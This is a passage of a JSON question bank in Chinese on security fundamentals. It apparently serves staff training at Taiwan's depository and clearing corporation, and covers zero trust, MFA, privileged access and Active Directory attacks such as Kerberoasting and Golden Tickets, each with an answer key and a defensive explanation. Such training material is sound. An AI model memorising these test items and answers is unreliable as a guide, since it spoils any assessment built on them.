      "answer": "A",
      "analysis": "對稱加密（AES）速度極快適合巨量檔案，但私鑰留於本機會被逆向取得；混合加密將 AES 金鑰用 RSA 公鑰加密，唯有攻擊者持有的 RSA 私鑰方能解密。",
      "detailedExplanation": {
        "keyConcept": "勒索軟體混合式加密原理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "此架構使得受害者即便傾印出勒索程式二進位碼，因公鑰加密特性，在數學上依然完全無法逆向還原檔案，徹底封死本地破解可能。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，兼顧加密效率與私鑰不可逆向性。(B) 錯誤。(C) 錯誤，非對稱加密速度遠慢於對稱加密。(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "由於現代勒索病毒數學層面無法被破解，集保結算所之防禦重心完全置於「事前阻斷」與「不可變離線備份 (WORM)」。"
          }
        ]
      }
    },
    {
      "id": 41,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "零信任架構 (ZTA)",
      "stem": "美國國家標準暨技術研究院 (NIST SP 800-207) 所定義的零信任架構（Zero Trust Architecture），其三大根本核心原則為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "預設信任內部網路、單一邊界防禦、集中管理密碼"
        },
        {
          "label": "B",
          "text": "持續驗證 (Verify explicitly)、最低權限原則 (Use least privilege access)、假設已遭入侵 (Assume breach)"
        },
        {
          "label": "C",
          "text": "完全取消所有身分驗證、允許匿名存取、取消日誌記錄以提升效率"
        },
        {
          "label": "D",
          "text": "僅防護實體伺服器、忽略雲端環境、全面信任員工個人設備"
        }
      ],
      "answer": "B",
      "analysis": "零信任打破了傳統「內網即可信」的邊界概念，核心思想為：永遠不要信任，始終進行驗證 (Never Trust, Always Verify)。",
      "detailedExplanation": {
        "keyConcept": "零信任三大核心指導原則 (NIST SP 800-207)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "任何存取請求（無論來自企業內部或外部）均須基於使用者、裝置、位置等多維訊號即時驗證，並僅授予完成任務所需的最小權限，同時預設攻擊者已潛伏於網路內。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 為傳統縱深邊界防護思維，已被證實無法抵禦內網橫向攻擊。(B) 正確，零信任三大支柱。(C)(D) 完全背離資訊安全原則。"
          },
          {
            "title": "集保實務連結",
            "content": "臺灣集保結算所依金管會「金融資安行動方案 2.0」全面推動零信任架構，優先落實身分與設備鑑別。"
          }
        ]
      }
    },
    {
      "id": 42,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "多因子認證 (MFA)",
      "stem": "多因子認證（Multi-Factor Authentication, MFA）要求結合不同類型的鑑別因子。下列哪一組組合屬於「真實且符合規範的多因子（至少跨越兩種不同類型）」？",
      "options": [
        {
          "label": "A",
          "text": "使用者記憶的一組靜態密碼 ＋ 該帳號的出生年月日"
        },
        {
          "label": "B",
          "text": "使用者記憶的靜態密碼 (Knowledge) ＋ 實體 FIDO2 安全金鑰 (Possession)"
        },
        {
          "label": "C",
          "text": "第一組密碼 ＋ 第二組由使用者自行設定的提示問題答案"
        },
        {
          "label": "D",
          "text": "使用者的英文字母密碼 ＋ 數字密碼"
        }
      ],
      "answer": "B",
      "analysis": "MFA 三大因子：所知 (Knowledge: 密碼/PIN)、所有 (Possession: 權杖/硬體Key/手機)、所是 (Inherence: 指紋/臉部/生物特徵)。相同類型因子疊加不算多因子。",
      "detailedExplanation": {
        "keyConcept": "MFA 鑑別因子類型分類",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "僅有跨越不同類別（如 Knowledge + Possession）才能抵禦單一維度的憑證外洩威脅。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(C)(D) 全部都屬於「你所知道的 (What you know)」同一維度因子，本質上仍為單因子。(B) 正確，跨越知識型與擁有型兩大維度。"
          },
          {
            "title": "集保實務連結",
            "content": "集保全體同仁登入 OA 辦公環境與 VPN 遠距連線，強制使用跨維度多因子認證。"
          }
        ]
      }
    },
    {
      "id": 43,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "多因子認證 (MFA)",
      "stem": "攻擊者在取得同仁帳號密碼後，深夜向該員工手機連續發送數十次 Authenticator 登入核准推播，誘騙疲憊或不耐煩的使用者誤按「核准」，此種攻擊手法及最佳技術反制措施為？",
      "options": [
        {
          "label": "A",
          "text": "MFA 疲勞攻擊 (MFA Fatigue)；最佳對策是啟用 Authenticator「數字比對 (Number Matching)」"
        },
        {
          "label": "B",
          "text": "SYN Flood 攻擊；最佳對策是增加網路頻寬"
        },
        {
          "label": "C",
          "text": "ARP 欺騙；最佳對策是更換實體網路線"
        },
        {
          "label": "D",
          "text": "SQL 注入；最佳對策是重灌資料庫"
        }
      ],
      "answer": "A",
      "analysis": "MFA Fatigue (MFA Bombing) 利用人性心理弱點；啟用數字比對 (Number Matching) 後，使用者必須在手機端輸入登入螢幕上顯示的兩位隨機數字才能放行，徹底廢除盲目點擊核准的漏洞。",
      "detailedExplanation": {
        "keyConcept": "MFA 疲勞攻擊防禦與 Number Matching",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "微軟 Authenticator 現已預設全面強制開啟 Number Matching，並可結合地理位置與應用程式名稱提示，大幅降低憑證遭冒用機率。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，精準指明攻擊名稱與技術反制手段。(B)(C)(D) 與 MFA 授權機制無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所已將所有員工行動 Authenticator 全面強制升級為數字比對模式，杜絕疲勞推播攻擊。"
          }
        ]
      }
    },
    {
      "id": 44,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "無密碼與 FIDO2",
      "stem": "FIDO2 (WebAuthn / CTAP2) 標準被國際公認為「具備抗網路釣魚能力的多因子認證（Phishing-Resistant MFA）」，其根本技術原因為何？",
      "options": [
        {
          "label": "A",
          "text": "因為 FIDO2 採用了 1024 碼的超長文字密碼讓攻擊者無法背誦"
        },
        {
          "label": "B",
          "text": "登入時的加密 challenge 過程嚴格綁定瀏覽器造訪的網域來源（Origin Binding），在釣魚網站上私鑰不會被觸發，假網站無法竊取憑證"
        },
        {
          "label": "C",
          "text": "FIDO2 僅允許在離線無網路的孤島電腦上運作"
        },
        {
          "label": "D",
          "text": "因為 FIDO2 規定只能在每週一上午使用"
        }
      ],
      "answer": "B",
      "analysis": "FIDO2 基於非對稱公私鑰架構，且瀏覽器底層會自動帶入當前 URL 的 Origin。使用者即使誤入釣魚網址，FIDO2 金鑰比對網域不符即拒絕簽署 Challenge，從根本上杜絕釣魚竊密。",
      "detailedExplanation": {
        "keyConcept": "FIDO2 抵抗釣魚攻擊的核心機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "傳統 OTP 與推播簡訊均可被攻擊者架設的反向代理釣魚網站 (如 Evilginx) 即時攔截 Session Cookie，唯有 FIDO2/WebAuthn 具備 Origin 繫結保護。"
          },
          {
            "title": "選項辨析",
            "content": "(A) FIDO2 屬於無密碼架構，不使用文字密碼。(B) 正確，Origin Binding 與非對稱簽章防釣魚。(C)(D) 荒謬選項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保主管機關與金管會推動關鍵系統導入 FIDO2 硬體金鑰，強化特權管理員存取防禦。"
          }
        ]
      }
    },
    {
      "id": 45,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點身分鑑別",
      "stem": "Windows Hello for Business (WHfB) 在現代企業端點防護中，相較於傳統密碼登入具有極高安全性，下列敘述何者最正確？",
      "options": [
        {
          "label": "A",
          "text": "WHfB 會將使用者的臉部與指紋照片明文上傳至微軟公開雲端供比對"
        },
        {
          "label": "B",
          "text": "WHfB 採用非對稱金鑰對，私鑰安全儲存於本機硬體 TPM 晶片內且永不離開該裝置，PIN 碼僅在該特定設備本機有效"
        },
        {
          "label": "C",
          "text": "WHfB 允許攻擊者在其他任意電腦上輸入相同的本機 PIN 碼直接登入該帳號"
        },
        {
          "label": "D",
          "text": "WHfB 每次登入都會自動將網域管理員密碼寫入桌面文字檔"
        }
      ],
      "answer": "B",
      "analysis": "WHfB 的 PIN 碼或生物特徵並非傳輸到網路的密碼，而是用來解鎖本地 TPM 晶片私鑰的鑰匙。即使 PIN 碼洩漏，沒有該台特定實體電腦硬體 TPM 也完全無法登入。",
      "detailedExplanation": {
        "keyConcept": "Windows Hello for Business 硬體綁定機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "此機制兼顧了使用者體驗（無感秒登）與頂級安全性（抗重送、抗鍵盤側錄、抗資料庫撞庫）。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 生物特徵轉換為本地 hash 且永不離開設備。(B) 正確，TPM 綁定與非對稱金鑰。(C) PIN 碼僅對單一本機硬體有效，無法跨機使用。(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保配發之公務筆記型電腦全面啟用 Windows Hello for Business，打造無密碼安全辦公環境。"
          }
        ]
      }
    },
    {
      "id": 46,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "條件式存取",
      "stem": "在微軟 Entra ID (Azure AD) 的條件式存取原則（Conditional Access Policy）架構中，下列何者不屬於評估存取決策的「信號（Signals）」？",
      "options": [
        {
          "label": "A",
          "text": "使用者身分與所屬群組 (User & Group membership)"
        },
        {
          "label": "B",
          "text": "裝置狀態（是否為 Intune 標記為符合合規基準之裝置）"
        },
        {
          "label": "C",
          "text": "當天臺灣證券交易所之集中市場大盤收盤指數點數"
        },
        {
          "label": "D",
          "text": "即時登入風險等級 (Sign-in risk detected by Machine Learning)"
        }
      ],
      "answer": "C",
      "analysis": "條件式存取原則根據：使用者身分、裝置合規性、位置 (IP/地理)、存取應用程式及即時威脅風險等訊號動態決定是否放行、要求 MFA 或直接封鎖。",
      "detailedExplanation": {
        "keyConcept": "條件式存取 (Conditional Access) 決策模型",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "條件式存取是零信任政策決策點 (Policy Decision Point, PDP) 的核心實現，確保只有「合格身分在健康設備於受控環境」下才能存取企業資料。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(B)(D) 均為微軟標準條件式存取核心信號。(C) 股票指數非資安存取評估信號。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所配置條件式存取原則，非合規列管電腦即便帳密正確亦嚴禁存取內部公文與核心雲端系統。"
          }
        ]
      }
    },
    {
      "id": 47,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "特權帳號管理 (PAM)",
      "stem": "企業網域內若成百上千台 Windows 電腦均使用相同的預設本機 Administrator 密碼，攻擊者極易利用 Pass-the-Hash 橫向擴散。為解決此問題，微軟官方提供的最佳解法為？",
      "options": [
        {
          "label": "A",
          "text": "將所有電腦的本機 Administrator 密碼全部改為 123456"
        },
        {
          "label": "B",
          "text": "部署 Windows LAPS (Local Administrator Password Solution)，為每台主機自動產生隨機、定期輪更且儲存於 AD/Entra ID 屬性中的專屬密碼"
        },
        {
          "label": "C",
          "text": "直接將每台電腦的本機 Administrator 帳號新增至 Domain Admins 群組"
        },
        {
          "label": "D",
          "text": "停用所有電腦的防火牆以便管理員排查"
        }
      ],
      "answer": "B",
      "analysis": "Windows LAPS 能自動化管理網域加入電腦的本機系統管理員密碼，確保每台主機密碼各不相同且定期輪替，只有被授權的管理員才能自 AD 讀取。",
      "detailedExplanation": {
        "keyConcept": "Windows LAPS 防禦原理與管理效益",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "徹底破除 Pass-the-Hash 橫向移動的連鎖反應，即使攻擊者攻破單一電腦，傾印出本機 Administrator 密碼也無法登入其他任何主機。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 更加危險。(B) 正確，微軟標準本機管理員密碼治理方案。(C) 災難性錯誤設定。(D) 破壞安全邊界。"
          },
          {
            "title": "集保實務連結",
            "content": "集保所有 OA 端點與伺服器均已納入 LAPS 管理，杜絕共用管理密碼帶來的橫向滲透威脅。"
          }
        ]
      }
    },
    {
      "id": 48,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "特權存取管理 (PAM)",
      "stem": "在微軟企業身分安全架構中，「Just-In-Time (JIT)」特權存取的核心理念為何？",
      "options": [
        {
          "label": "A",
          "text": "讓所有員工永久擁有 Domain Admins 最高特權以方便隨時辦公"
        },
        {
          "label": "B",
          "text": "管理者平時使用一般低權限帳號，僅在確有維運或緊急變更需求時，經審批限時（如 2 小時）啟用特權身分，逾時自動收回"
        },
        {
          "label": "C",
          "text": "要求工程師在每次打卡上班時重新安裝一次作業系統"
        },
        {
          "label": "D",
          "text": "只有在午休時間才允許管理員登入系統"
        }
      ],
      "answer": "B",
      "analysis": "JIT (及時存取) 旨在消除「常設特權 (Standing Access)」，大幅縮短攻擊者透過釣魚劫持特權帳號的機會窗口。",
      "detailedExplanation": {
        "keyConcept": "Just-In-Time (JIT) 與特權身分管理 (PIM)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "結合 Privileged Identity Management (PIM)，特權操作均有工單審批紀錄、多因子驗證要求與存取時間上限，完全符合金融內控查核要求。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 嚴重違反最小權限原則。(B) 正確，按需動態提升、限時收回。(C)(D) 與資安授權邏輯無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的系統管理員維運伺服器時，嚴格遵循 JIT 機制發起權限提升申請，避免常設特權暴露。"
          }
        ]
      }
    },
    {
      "id": 49,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "身分鑑別與攻擊防禦",
      "stem": "攻擊者向 Active Directory 網域控制站針對已註冊服務主體名稱（SPN）的帳號請求 Kerberos TGS 票據，並將該票據匯出至本機進行離線暴力破解以獲取服務帳號密碼，此攻擊稱為？",
      "options": [
        {
          "label": "A",
          "text": "Kerberoasting 攻擊"
        },
        {
          "label": "B",
          "text": "DDoS 阻斷服務攻擊"
        },
        {
          "label": "C",
          "text": "跨站偽造請求 (CSRF)"
        },
        {
          "label": "D",
          "text": "ARP 欺騙"
        }
      ],
      "answer": "A",
      "analysis": "Kerberoasting 利用任何通過認證的網域使用者均可向 KDC 索取任一註冊有 SPN 的服務帳號之 TGS 票據特性，在離線端以字典檔破解其 RC4/AES 加密金鑰。",
      "detailedExplanation": {
        "keyConcept": "Kerberoasting 攻擊機制與 gMSA 防禦",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "防禦措施包括：服務帳號採用 25 碼以上隨機複雜密碼、優先遷移至群組受管理服務帳戶 (gMSA) 自動輪更，以及監控大量的 RC4 加密 TGS 請求 (Event ID 4769)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Kerberoasting。(B) 阻斷服務。(C) Web 漏洞。(D) 網路層欺騙。"
          },
          {
            "title": "集保實務連結",
            "content": "集保網域服務帳號全面改採 gMSA，使 Kerberoasting 無法破解自動維護的高強度金鑰。"
          }
        ]
      }
    },
    {
      "id": 50,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "身分鑑別與攻擊防禦",
      "stem": "在 Active Directory 中，若某帳號被勾選了「不需要 Kerberos 預先驗證 (Do not require Kerberos preauthentication)」，攻擊者可發動何種攻擊在不引起帳號鎖定的情況下離線破解密碼？",
      "options": [
        {
          "label": "A",
          "text": "AS-REP Roasting 攻擊"
        },
        {
          "label": "B",
          "text": "SYN Flood 攻擊"
        },
        {
          "label": "C",
          "text": "緩衝區溢位攻擊"
        },
        {
          "label": "D",
          "text": "重播攻擊"
        }
      ],
      "answer": "A",
      "analysis": "若停用預先驗證，KDC 在收到 AS-REQ 時不會驗證使用者密碼加密的時間戳，直接回覆包含用使用者密碼雜湊加密的 AS-REP 封包，攻擊者即可拿取此封包離線破解。",
      "detailedExplanation": {
        "keyConcept": "AS-REP Roasting 漏洞與檢測",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "資安維運可透過 PowerShell `Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True}` 清查網域中所有存在此危險配置的帳號並立即取消勾選。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，AS-REP Roasting。(B) 網路泛洪。(C) 記憶體崩潰漏洞。(D) 封包重送。"
          },
          {
            "title": "集保實務連結",
            "content": "集保定期執行 Active Directory 資安弱點健康檢查，確保所有網域使用者均強制開啟 Kerberos 預先驗證。"
          }
        ]
      }
    },
    {
      "id": 51,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域特權防護",
      "stem": "在 Active Directory 遭受嚴重滲透時，攻擊者若取得網域控制站上的哪一個特殊內建帳號的密碼雜湊，即可偽造任意網域使用者的黃金票據（Golden Ticket），達成完全控制全網域？",
      "options": [
        {
          "label": "A",
          "text": "KRBTGT 帳號"
        },
        {
          "label": "B",
          "text": "Guest 訪客帳號"
        },
        {
          "label": "C",
          "text": "DefaultAccount"
        },
        {
          "label": "D",
          "text": "HomeGroupUser$"
        }
      ],
      "answer": "A",
      "analysis": "KRBTGT 是 Kerberos 密鑰發放服務的帳號，其金鑰用於對全網域所有 TGT 票據進行簽章與加密。一旦外洩，攻擊者可偽造永不過期的任意管理員票據。",
      "detailedExplanation": {
        "keyConcept": "Golden Ticket 與 KRBTGT 密碼重設",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "根除 Golden Ticket 的標準處置程序是：必須連續重設兩次 KRBTGT 帳號密碼（間隔需大於 Kerberos 票據最大生存期，通常 10 小時），使舊票據與歷史快取全部失效。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，KRBTGT 是 Kerberos KDC 根金鑰所繫。(B) 預設停用之訪客帳號。(C)(D) 低權限帳號。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所每年均排定專門維護窗口，落實標準的 KRBTGT 雙次密碼輪更作業，防止隱蔽後門。"
          }
        ]
      }
    },
    {
      "id": 52,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域特權防護",
      "stem": "「白銀票據 (Silver Ticket)」攻擊與「黃金票據 (Golden Ticket)」攻擊的主要差異為何？",
      "options": [
        {
          "label": "A",
          "text": "白銀票據僅偽造特定目標服務（如 CIFS, MSSQL）的 TGS 票據，不需與 KDC 溝通，也不需要 KRBTGT 密鑰，僅需該服務帳號的密碼雜湊"
        },
        {
          "label": "B",
          "text": "白銀票據只能攻擊 Linux 系統，無法在 Windows 運作"
        },
        {
          "label": "C",
          "text": "白銀票據必須在實體機房拔掉網路線才能發動"
        },
        {
          "label": "D",
          "text": "白銀票據會自動將所有使用者帳號密碼傳送到公開社群媒體"
        }
      ],
      "answer": "A",
      "analysis": "Silver Ticket 偽造的是 TGS 服務票據，因此連線目標服務時完全繞過網域控制站 (DC)，DC 端甚至完全無登入日誌，具備極高的隱蔽性。",
      "detailedExplanation": {
        "keyConcept": "Silver Ticket 攻擊特徵與防護",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "防禦 Silver Ticket 依賴於：加強服務帳號密碼強度 (AES)、阻斷本機 SAM/LSASS 傾印以及啟用服務端的 PAC 驗證。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，精闢指出兩者之作用範疇與通訊差異。(B)(C)(D) 與技術實況不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保對關鍵應用伺服器落實服務帳號最小化與 PAC 嚴格校驗，防禦偽造 TGS 繞過認證。"
          }
        ]
      }
    },
    {
      "id": 53,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網域安全加固",
      "stem": "微軟傳統 Active Directory 階層管理架構（Tier Model）將資產劃分為 Tier 0、Tier 1 與 Tier 2。其中 OA 辦公同仁的個人電腦與一般印表機，屬於哪一個階層？",
      "options": [
        {
          "label": "A",
          "text": "Tier 0 (控制層：網域控制站、PKI、身分驗證伺服器)"
        },
        {
          "label": "B",
          "text": "Tier 1 (伺服器層：企業應用伺服器、資料庫、檔案伺服器)"
        },
        {
          "label": "C",
          "text": "Tier 2 (使用者與端點層：OA 個人電腦、筆電、行動裝置)"
        },
        {
          "label": "D",
          "text": "Tier 99 (外太空衛星通訊層)"
        }
      ],
      "answer": "C",
      "analysis": "Tier Model 核心規範：高階層管理員嚴禁登入低階層設備（例如 Tier 0 網域管理員絕對禁止登入 Tier 2 OA 電腦），防止憑證外洩後全網遭攻陷。",
      "detailedExplanation": {
        "keyConcept": "Active Directory 階層式管理模型 (Tier Model)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Tier 2 屬於最容易受釣魚郵件與惡意軟體侵襲的端點層，嚴禁在此層留下任何 Tier 0/Tier 1 的特權帳號登入快取與記憶體憑證。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 為最高安全控制面。(B) 為企業業務應用伺服器。(C) 正確，Tier 2 為使用者端點。(D) 幽默干擾項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保嚴格落實階層隔離，網域管理員日常辦公使用專屬 PAW (特權存取工作站)，絕不使用一般 OA 電腦進行網域管理。"
          }
        ]
      }
    },
    {
      "id": 54,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "服務帳號安全",
      "stem": "Active Directory 提供的「群組受管理服務帳戶 (Group Managed Service Accounts, gMSA)」相較於傳統一般使用者服務帳號，其最顯著的資安優勢為何？",
      "options": [
        {
          "label": "A",
          "text": "gMSA 的密碼完全交由網域控制站自動產生與定期輪更（高達 120 碼），管理者無需手動維護且帳號無法進行互動式登入"
        },
        {
          "label": "B",
          "text": "gMSA 帳號密碼永久固定為空白，不需任何驗證"
        },
        {
          "label": "C",
          "text": "gMSA 只能在未聯網的單機上運作"
        },
        {
          "label": "D",
          "text": "gMSA 允許任意外部網路 IP 進行遠端連線"
        }
      ],
      "answer": "A",
      "analysis": "gMSA 解決了傳統服務帳號「密碼過期導致業務中斷」或「管理員設為永不過期而遭破解」的兩難，由 AD 底層自動管理，大幅提升系統抗攻擊性。",
      "detailedExplanation": {
        "keyConcept": "gMSA 自動密碼管理與安全機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "gMSA 同時限制帳號無法登入互動式桌面，即使被攻擊者偵測到 SPN 也無法直接登入或透過簡單字典檔爆破。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，自動生成、輪更、防互動登入。(B)(C)(D) 與 gMSA 特性完全相反。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在 Windows 排程工作、IIS 應用程式集區與背景服務中廣泛採用 gMSA，徹底免除人工維護密碼外洩風險。"
          }
        ]
      }
    },
    {
      "id": 55,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "混合雲身分管理",
      "stem": "在企業將地端 Active Directory 同步至 Microsoft Entra ID (Azure AD) 的混合身分架構中，「密碼雜湊同步 (Password Hash Sync, PHS)」的運作機制為何？",
      "options": [
        {
          "label": "A",
          "text": "將使用者明文密碼直接以 HTTP 明文上傳到網際網路"
        },
        {
          "label": "B",
          "text": "將地端 AD 的密碼雜湊值（NTLM Hash）經過額外 1000 次 SHA-256 單向多次雜湊後同步至雲端，雲端不保存明文或原始 NTLM 雜湊"
        },
        {
          "label": "C",
          "text": "在雲端完全不儲存任何身分資訊，每次登入均需由地端伺服器撥號接聽"
        },
        {
          "label": "D",
          "text": "強制所有使用者每天重新輸入新密碼 50 次"
        }
      ],
      "answer": "B",
      "analysis": "PHS 提供極高的可用性（地端網災時雲端仍可登入），且其安全架構確保微軟雲端絕無可能還原出原始明文或地端原始 NTLM 雜湊。",
      "detailedExplanation": {
        "keyConcept": "Microsoft Entra Connect 密碼雜湊同步 (PHS) 安全性",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "PHS 亦支援外洩憑證偵測 (Leaked Credentials Detection)，微軟會自動比對暗網公開的洩漏名冊，主動警示管理者重設密碼。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 絕不上傳明文。(B) 正確，多次單向加密雜湊。(C) 此為傳遞驗證 (PTA) 或 ADFS 聯邦特性。(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所在混合身分架構採用安全加固之同步設定，並結合條件式存取落實全方位身分治理。"
          }
        ]
      }
    },
    {
      "id": 56,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "存取控制模型",
      "stem": "在權限管理模型中，「基於屬性的存取控制 (Attribute-Based Access Control, ABAC)」相較於傳統「基於角色的存取控制 (RBAC)」，其最大優勢在於？",
      "options": [
        {
          "label": "A",
          "text": "完全不考慮使用者身分，採取隨機抽籤授權"
        },
        {
          "label": "B",
          "text": "能動態結合主體屬性（部門、職級）、資源屬性（機密等級）、環境屬性（存取時間、來源 IP、設備合規性）做出精細且情境感知（Context-aware）的授權決定"
        },
        {
          "label": "C",
          "text": "僅能在古代大型主機上使用，現代作業系統無法支援"
        },
        {
          "label": "D",
          "text": "大幅增加系統管理員的手動指派角色負擔"
        }
      ],
      "answer": "B",
      "analysis": "ABAC 提供現代零信任所需的動態彈性，解決了傳統 RBAC 在跨維度複雜環境下產生的「角色爆炸 (Role Explosion)」難題。",
      "detailedExplanation": {
        "keyConcept": "ABAC vs RBAC 在零信任架構中的應用",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "例如：「僅允許 [證券服務部] 員工在 [上班時間內] 從 [合規端點] 讀取標記為 [極機密] 的集保檔案」，即為典型的 ABAC 實踐。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 隨機授權荒謬。(B) 正確，精確描述 ABAC 之動態多屬性判定。(C)(D) 與事實相反。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在敏感資料防護與文件保護 (AIP) 領域積極推動 ABAC 標籤動態控制。"
          }
        ]
      }
    },
    {
      "id": 57,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "條件式存取與設備合規",
      "stem": "在微軟條件式存取原則中，設定「要求裝置標示為符合規範 (Require device to be marked as compliant)」時，該合規狀態主要是由下列哪一項系統評估後回報給 Entra ID？",
      "options": [
        {
          "label": "A",
          "text": "Microsoft Intune 或已整合之合格第三方 MDM/UEM 系統"
        },
        {
          "label": "B",
          "text": "本機的小算盤 (calc.exe)"
        },
        {
          "label": "C",
          "text": "公務車的 GPS 衛星導航系統"
        },
        {
          "label": "D",
          "text": "辦公室門禁卡感應機"
        }
      ],
      "answer": "A",
      "analysis": "MDM (Intune) 負責持續評估端點的作業系統補丁等級、BitLocker 加密啟用、防毒運作狀態與密碼複雜度，確認全數合規方回傳 Compliant 旗標。",
      "detailedExplanation": {
        "keyConcept": "Intune 裝置合規性策略 (Compliance Policies)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "若端點被偵測到防毒關閉或存在高危弱點，Intune 立即將其標記為 Non-compliant，條件式存取將在數秒內阻斷其對內部業務系統的存取。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Intune/MDM 是合規評估引擎。(B)(C)(D) 與電腦合規無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保所有 OA 終端均需符合 Intune 合規基準（如 BitLocker 開啟、Defender 即時防護啟動）方可存取公務資源。"
          }
        ]
      }
    },
    {
      "id": 58,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "特權身分管理",
      "stem": "在 Microsoft Entra ID (Azure AD) 中，針對具備高權限之系統管理員帳號，提供「特權身分角色啟用審批、啟動多因子認證、指定時間限制與即時告警」的防護服務稱為？",
      "options": [
        {
          "label": "A",
          "text": "Microsoft Entra Privileged Identity Management (PIM)"
        },
        {
          "label": "B",
          "text": "Windows 記事本"
        },
        {
          "label": "C",
          "text": "OneDrive 同步小幫手"
        },
        {
          "label": "D",
          "text": "Office 拼字檢查工具"
        }
      ],
      "answer": "A",
      "analysis": "Entra ID PIM (特權身分管理) 是微軟雲端環境防護特權帳號的王牌工具，落實 JIT (Just-In-Time) 與 JEA (Just-Enough-Administration)。",
      "detailedExplanation": {
        "keyConcept": "Microsoft Entra PIM 核心功能",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "管理者平時為「合格身分（Eligible）」，需執行特權任務時發起「啟動（Activate）」，經主管審批或驗證 MFA 後獲得有限時效（如 4 小時）權限，全程留存審計日誌。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，PIM。(B)(C)(D) 無特權治理功能。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的雲端管理員帳號全面納入 PIM 列管，消除常駐 Global Administrator 帶來的被劫持隱患。"
          }
        ]
      }
    },
    {
      "id": 59,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "實體安全鑑別",
      "stem": "在金融核心系統中，使用硬體晶片卡（Smart Card / PIV）作為管理員登入網域之雙因子憑證，其最大抗攻擊優勢在於？",
      "options": [
        {
          "label": "A",
          "text": "智慧卡上的私鑰在卡片製造出廠或寫入時即鎖定在硬體防篡改晶片 (Secure Element) 內，無法被任何軟體命令直接複製或傾印"
        },
        {
          "label": "B",
          "text": "智慧卡可以當作開瓶器使用，增加多功能性"
        },
        {
          "label": "C",
          "text": "智慧卡不需要任何驅動程式與讀卡機即可隔空通訊"
        },
        {
          "label": "D",
          "text": "智慧卡密碼會自動印在卡片背面上方便記憶"
        }
      ],
      "answer": "A",
      "analysis": "智慧卡將私鑰嚴格限制在硬體安全模組內，所有加密運算均在卡片晶片內部完成，即使宿主電腦遭木馬感染，攻擊者也無法抽出數位私鑰。",
      "detailedExplanation": {
        "keyConcept": "Smart Card / PIV 憑證登入之不可複製性",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "拔除智慧卡可設定立即自動鎖定工作階段，大幅降低離座未鎖螢幕帶來的實體竄改風險。"
          },
          {
